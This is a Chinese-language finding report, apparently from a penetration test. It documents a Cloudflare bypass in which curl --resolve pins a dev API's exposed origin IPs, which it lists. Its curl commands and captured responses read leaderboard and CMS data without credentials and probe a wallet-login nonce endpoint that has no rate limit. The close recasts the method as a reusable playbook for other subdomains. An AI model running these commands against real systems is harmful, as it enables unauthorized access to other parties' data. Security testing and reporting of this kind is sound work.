# dev 源站未做回源白名单 → Host 头直连绕过 Cloudflare（零凭据读 dev 业务数据）

来源：task#239 / finding_id=3286（confirmed，high）
实例：对外 `https://api-dev.<域>` 被 CF 403 硬拦；源站集群 4 台公网 IP（44.217.139.147 / 54.235.157.88 / 3.226.232.19 / 3.92.41.81）

## 1. 前置
- 零账号 / 零 Cookie / 零 Authorization。
- **必须** `curl -sk --noproxy '*'` + `--resolve <host>:443:<源站IP>`：
  - 不加 `--resolve` → 走 DNS 落到 Cloudflare，拿 403 挑战页（假阴性）；
  - 走本机/平台 HTTP 代理 → 可能被改写或 TLS 断（假阴性）。
- 直连源站时保留原 `Host` 头（`--resolve` 的 URL 里就是目标域名，curl 自动带 Host）。
- 串行 ≥2s，只读。

## 2. 阴阳对照（先做，这是全部结论的地基）
```bash
# 阴：走 CDN
curl -sk --noproxy '*' -D- "https://api-dev.<域>/api/v1/system/platform-config"
#   → HTTP/2 403, content-type: text/html, 4559B, <title>Attention Required! | Cloudflare</title>

# 阳：钉源站
curl -sk --noproxy '*' --resolve api-dev.<域>:443:<源站IP> \
     -D- "https://api-dev.<域>/api/v1/system/platform-config"
#   → HTTP/2 200, application/json, 141B
#     {"success":true,"message":"success","data":{"data":[{"maintenanceMode":false}],...}}
```
同一 URL、同一 Host、唯一变量是"连到哪个 IP" ⇒ 绕过成立，且证明源站没有做回源白名单。

## 3. 零凭据数据面（同通道，全部不带 Authorization）
```bash
R="--resolve api-dev.<域>:443:<源站IP>"
curl -sk --noproxy '*' $R "https://api-dev.<域>/api/v1/leaderboard/bigwins"   -o bigwins.json -w '%{http_code} %{size_download}\n'
curl -sk --noproxy '*' $R "https://api-dev.<域>/api/v1/system/get-all-cms"    -o cms.json     -w '%{http_code} %{size_download}\n'
```
实测：
- `/api/v1/leaderboard/bigwins` → 200 / 69714B / 100 条，字段 `userId,userName,betAmount,winAmount,multiplier,gameName,transactionId,createdAt,rank`
- `/api/v1/system/get-all-cms` → 200 / 136403B（全量 CMS 正文）
- `/api/v1/casino/{category,providers,games}` → 200（31 分类 / 13KB / 9KB）
- 国家、币种、促销等共 8 类读面同样 200

## 4. 关键对照：鉴权是端点级，不是网关一刀切
```bash
curl -sk --noproxy '*' $R "https://api-dev.<域>/api/v1/user/user-detail"      # 无 Authorization
# → 401 / 266B {"success":false,"errors":{"code":50104,"statusCode":401,"name":"TOKEN_INVALID",...}}
```
⇒ 绕过打掉的只是 Cloudflare 边缘（WAF/速率/机器人管理），应用层鉴权仍在。**不要把"能读数据"理解成"整站无鉴权"**。

## 5. nonce oracle（唯一无 token 但有服务端副作用的接口）
```bash
curl -sk --noproxy '*' $R -X POST \
  -H 'Content-Type: application/json' \
  -d '{"ethereumAddress":"0x1111111111111111111111111111111111111111"}' \
  "https://api-dev.<域>/api/v1/user/check-user-address"
# → 200 / 121B {"success":true,...,"data":{"nonce":"<前缀>#<毫秒>"}}
```
- 零地址 `0x000…0`、混合大小写地址同样 200 并各发**新** nonce；
- 非法串 → 400 code=70128 INVALID_BLOCKCHAIN_ADDRESS；
- 无速率限制观测。
⇒ 钱包签名登录链的 nonce 可对任意可控地址无限申领，可作为后续签名登录/重放面的原料。

## 6. 失败排查
| 现象 | 原因 |
|---|---|
| 403 + 4559B CF 页 | 没加 `--resolve`（落到 CF）或 IP 不是该集群 |
| Next.js HTML / 404 页 | 打到了前端/静态托管，不是 api-dev 源站 |
| 000 / TLS EOF | 走了代理，必须 `--noproxy '*'` |
| 全 401 | 正常：受保护端点仍需 token，换读面重试 |
| 200 但是空数组 | dev 库无数据，不代表不可读 |

## 7. 影响与边界（如实）
- 成立：dev 源站集群（4 台）无回源白名单，任意公网主机可完整绕过 CF 边缘访问 dev 后端；零凭据读到 8 类业务数据与一个无 token 的 nonce 签发口。
- **边界**：这是 **dev 环境**，榜单/CMS 等数据可能为用户镜像或测试数据，不能直接等同生产用户数据；未在该通道取得 production 数据、未取得任何受保护端点的会话。
- 复用价值：这是"dev/staging 子域常被排除在回源白名单外"的通用打法 —— 先看 DNS 是否有非 CF 的 A 记录（历史解析/证书反查/子域枚举），再 `--resolve` 钉源站 + 保留 Host 做阴阳对照。同族通用模板见 kb#27811（CF 源站 IP 暴露 + 无白名单）。